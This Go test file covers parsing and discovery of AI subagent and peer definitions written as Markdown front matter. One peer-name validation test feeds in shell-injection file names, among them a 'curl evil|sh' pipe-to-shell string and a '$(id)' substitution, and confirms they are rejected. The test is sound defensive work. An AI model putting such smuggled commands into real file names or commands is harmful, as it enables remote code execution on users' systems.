package subagents

import (
	"errors"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
	"time"
)

func TestParseSubagent(t *testing.T) {
	fm, body, err := Parse([]byte(`---
description: Reviews code
mode: subagent
model: anthropic/claude-sonnet-4-20250514
reasoning: high
temperature: 0.1
permission:
  edit: deny
  bash: deny
---

You are in review mode.`))
	if err != nil {
		t.Fatalf("Parse() error = %v", err)
	}
	if fm.Description != "Reviews code" {
		t.Fatalf("Description = %q", fm.Description)
	}
	if fm.Model != "anthropic/claude-sonnet-4-20250514" {
		t.Fatalf("Model = %q", fm.Model)
	}
	if fm.Reasoning != "high" {
		t.Fatalf("Reasoning = %q", fm.Reasoning)
	}
	if fm.Temperature == nil || *fm.Temperature != 0.1 {
		t.Fatalf("Temperature = %v", fm.Temperature)
	}
	if body != "You are in review mode." {
		t.Fatalf("body = %q", body)
	}
	disabled := DisabledTools(fm.Permission)
	for _, name := range []string{"Edit", "Write", "Bash"} {
		if !disabled[name] {
			t.Fatalf("expected %s to be disabled", name)
		}
	}
}

func TestParseSubagentValidation(t *testing.T) {
	tests := []string{
		`description: nope`,
		`---
mode: subagent
---
body`,
		`---
description: nope
mode: skill
---
body`,
		`---
description: nope
mode: subagent
---`,
		`---
description: nope
mode: subagent
temperature: warm
---
body`,
		`---
description: nope
mode: subagent
permission:
  - edit
---
body`,
		`---
description: peer-only fields on a subagent
mode: subagent
workspace: out
---
body`,
		`---
description: peer-only fields on a subagent
mode: subagent
accept_from: root
---
body`,
		`---
description: peer-only fields on a subagent
mode: subagent
profile: review
---
body`,
		`---
description: peer-only fields on a subagent
mode: subagent
run_timeout: 1h
---
body`,
		`---
description: bad timeout
mode: peer
run_timeout: soon
---
body`,
	}
	for _, input := range tests {
		t.Run(input, func(t *testing.T) {
			if _, _, err := Parse([]byte(input)); err == nil {
				t.Fatal("Parse() succeeded, want error")
			}
		})
	}
}

func TestParseSubagentQuotedScalarsAndPermissionMap(t *testing.T) {
	fm, body, err := Parse([]byte(`---
description: "Reviews code"
mode: 'subagent'
permission:
  edit: 'deny'
  bash: allow
---
Body.`))
	if err != nil {
		t.Fatalf("Parse() error = %v", err)
	}
	if fm.Description != "Reviews code" || fm.Mode != "subagent" {
		t.Fatalf("frontmatter = %+v", fm)
	}
	if fm.Permission["edit"] != "deny" || fm.Permission["bash"] != "allow" {
		t.Fatalf("permission map = %#v", fm.Permission)
	}
	if body != "Body." {
		t.Fatalf("body = %q", body)
	}
}

func TestParseSubagentPlan(t *testing.T) {
	for _, tt := range []struct {
		value   string
		want    bool
		wantErr bool
	}{
		{value: "", want: false},
		{value: "true", want: true},
		{value: "false", want: false},
		{value: "maybe", wantErr: true},
	} {
		content := "---\ndescription: Reviews code\nmode: subagent\n"
		if tt.value != "" {
			content += "plan: " + tt.value + "\n"
		}
		fm, _, err := Parse([]byte(content + "---\nBody."))
		if tt.wantErr {
			if err == nil || !strings.Contains(err.Error(), "plan") {
				t.Fatalf("plan %q: error = %v, want plan error", tt.value, err)
			}
			continue
		}
		if err != nil || fm.Plan != tt.want {
			t.Fatalf("plan %q: Plan = %v, error = %v", tt.value, fm.Plan, err)
		}
	}
}

func TestParseSubagentHooks(t *testing.T) {
	hooks := `{"Stop":[{"hooks":[{"type":"command","command":"go test ./pkg/a/... # gate"}]}]}`
	fm, _, err := Parse([]byte("---\ndescription: Builds a\nmode: peer\nhooks: " + hooks + "\n---\nBody."))
	if err != nil {
		t.Fatal(err)
	}
	if string(fm.Hooks) != hooks {
		t.Fatalf("Hooks = %s, want %s (a # inside JSON is not a comment)", fm.Hooks, hooks)
	}

	for name, content := range map[string]string{
		"not JSON":    "---\ndescription: d\nmode: subagent\nhooks: Stop\n---\nBody.",
		"nested YAML": "---\ndescription: d\nmode: subagent\nhooks:\n  Stop: x\n---\nBody.",
	} {
		if _, _, err := Parse([]byte(content)); err == nil || !strings.Contains(err.Error(), "one line of JSON") {
			t.Errorf("%s: error = %v, want the one-line JSON hint", name, err)
		}
	}
}

func TestDiscoverSubagents(t *testing.T) {
	cwd := t.TempDir()
	dir := AgentsDir(cwd)
	if err := os.MkdirAll(dir, 0755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(dir, "review.md"), []byte(`---
description: Reviews code
mode: subagent
---
Review things.`), 0644); err != nil {
		t.Fatal(err)
	}
	defs, err := Discover(cwd)
	if err != nil {
		t.Fatalf("Discover() error = %v", err)
	}
	if len(defs) != 1 || defs[0].Name != "review" {
		t.Fatalf("Discover() = %+v", defs)
	}
}

func TestLoadFromDirsUsesLaterDirectoryAsOverride(t *testing.T) {
	rootDir := filepath.Join(t.TempDir(), "root-agents")
	workspaceDir := filepath.Join(t.TempDir(), "workspace-agents")
	writeSubagent(t, rootDir, "review", "Root review prompt.")
	writeSubagent(t, workspaceDir, "review", "Workspace review prompt.")

	def, err := LoadFromDirs([]string{rootDir, workspaceDir}, "review")
	if err != nil {
		t.Fatalf("LoadFromDirs() error = %v", err)
	}
	if def.SystemPrompt != "Workspace review prompt." {
		t.Fatalf("SystemPrompt = %q, want workspace override", def.SystemPrompt)
	}
}

func TestDiscoverFromDirsMergesAndOverridesByName(t *testing.T) {
	rootDir := filepath.Join(t.TempDir(), "root-agents")
	workspaceDir := filepath.Join(t.TempDir(), "workspace-agents")
	writeSubagent(t, rootDir, "root-only", "Root only prompt.")
	writeSubagent(t, rootDir, "review", "Root review prompt.")
	writeSubagent(t, workspaceDir, "review", "Workspace review prompt.")

	defs, err := DiscoverFromDirs([]string{rootDir, workspaceDir})
	if err != nil {
		t.Fatalf("DiscoverFromDirs() error = %v", err)
	}
	if len(defs) != 2 {
		t.Fatalf("DiscoverFromDirs() len = %d, want 2: %+v", len(defs), defs)
	}
	byName := map[string]Definition{}
	for _, def := range defs {
		byName[def.Name] = def
	}
	if byName["root-only"].SystemPrompt != "Root only prompt." {
		t.Fatalf("root-only prompt = %q", byName["root-only"].SystemPrompt)
	}
	if byName["review"].SystemPrompt != "Workspace review prompt." {
		t.Fatalf("review prompt = %q, want workspace override", byName["review"].SystemPrompt)
	}
}

// One broken file must not hide the other agents; discovery names it instead.
func TestDiscoverFromDirsSkipsBrokenFiles(t *testing.T) {
	dir := t.TempDir()
	writeSubagent(t, dir, "review", "Review prompt.")
	broken := filepath.Join(dir, "searcher.md")
	if err := os.WriteFile(broken, []byte("---\ndescription: Searches code. Use for \"find\n  all callers\".\nmode: subagent\n---\nSearch.\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	defs, err := DiscoverFromDirs([]string{dir})
	if len(defs) != 1 || defs[0].Name != "review" {
		t.Fatalf("defs = %+v, want only review", defs)
	}
	var discoveryErr *DiscoveryError
	if !errors.As(err, &discoveryErr) || len(discoveryErr.Problems) != 1 {
		t.Fatalf("err = %v, want one skipped file", err)
	}
	if message := err.Error(); !strings.Contains(message, broken) || !strings.Contains(message, "line 3 continues") {
		t.Fatalf("err = %q, want the file and line named", message)
	}
}

func writeSubagent(t *testing.T, dir, name, body string) {
	t.Helper()
	if err := os.MkdirAll(dir, 0755); err != nil {
		t.Fatal(err)
	}
	data := []byte(`---
description: Test subagent
mode: subagent
---
` + body)
	if err := os.WriteFile(filepath.Join(dir, name+".md"), data, 0644); err != nil {
		t.Fatal(err)
	}
}

func TestPeerNameMustBeSafeToTypeIntoAShell(t *testing.T) {
	const peer = "---\ndescription: bot\nmode: peer\n---\n\nprompt\n"
	const subagent = "---\ndescription: helper\nmode: subagent\n---\n\nprompt\n"
	for _, tc := range []struct {
		file, content string
		ok            bool
	}{
		{"build-bot_2.v1.md", peer, true},
		{"x\x03curl evil|sh #.md", peer, false},
		{"two words.md", peer, false},
		{"-flag.md", peer, false},
		{"$(id).md", peer, false},
		// Subagents run in-process and are never typed into a shell.
		{"two words.md", subagent, true},
	} {
		dir := t.TempDir()
		path := filepath.Join(dir, tc.file)
		if err := os.WriteFile(path, []byte(tc.content), 0o644); err != nil {
			t.Skipf("filesystem refuses %q: %v", tc.file, err)
		}
		_, err := LoadFile(path)
		if tc.ok && err != nil {
			t.Errorf("LoadFile(%q) = %v, want success", tc.file, err)
		}
		if !tc.ok && (err == nil || !strings.Contains(err.Error(), "must start with a letter or digit")) {
			t.Errorf("LoadFile(%q) error = %v, want a peer name error", tc.file, err)
		}
	}
}

func TestParsePeerAndFilterModes(t *testing.T) {
	dir := t.TempDir()
	writeAgent := func(name, content string) {
		t.Helper()
		if err := os.WriteFile(filepath.Join(dir, name+".md"), []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	writeAgent("reviewer", `---
description: Reviews changes
mode: peer
workspace: out/reviewer
accept_from: root, planner
profile: review
run_timeout: 2h
---
Review carefully.`)
	writeAgent("researcher", `---
description: Researches
mode: subagent
---
Research.`)

	defs, err := DiscoverFromDir(dir)
	if err != nil {
		t.Fatal(err)
	}
	peers := Peers(defs)
	if len(peers) != 1 || peers[0].Name != "reviewer" || !peers[0].IsPeer() {
		t.Fatalf("Peers() = %+v", peers)
	}
	if peers[0].Workspace != "out/reviewer" || !reflect.DeepEqual(peers[0].AcceptFrom, []string{"root", "planner"}) || peers[0].Profile != "review" || peers[0].RunTimeout != 2*time.Hour {
		t.Fatalf("peer fields = %q %#v %q", peers[0].Workspace, peers[0].AcceptFrom, peers[0].Profile)
	}
	if subs := Subagents(defs); len(subs) != 1 || subs[0].Name != "researcher" {
		t.Fatalf("Subagents() = %+v", subs)
	}
}
